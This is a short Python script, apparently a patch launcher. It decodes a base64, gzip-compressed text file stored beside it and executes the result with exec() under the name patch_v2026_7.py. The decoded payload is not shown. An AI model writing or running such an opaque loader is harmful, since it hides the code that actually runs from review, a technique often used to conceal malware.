#!/usr/bin/env python3
import os,base64,gzip
here=os.path.dirname(os.path.abspath(__file__))
raw=open(os.path.join(here,"v7b64.txt"),"r").read().replace("\n","")
code=gzip.decompress(base64.b64decode(raw)).decode("utf-8")
exec(compile(code, os.path.join(here,"patch_v2026_7.py"), "exec"), {"__name__":"__main__","__file__":os.path.join(here,"patch_v2026_7.py")})
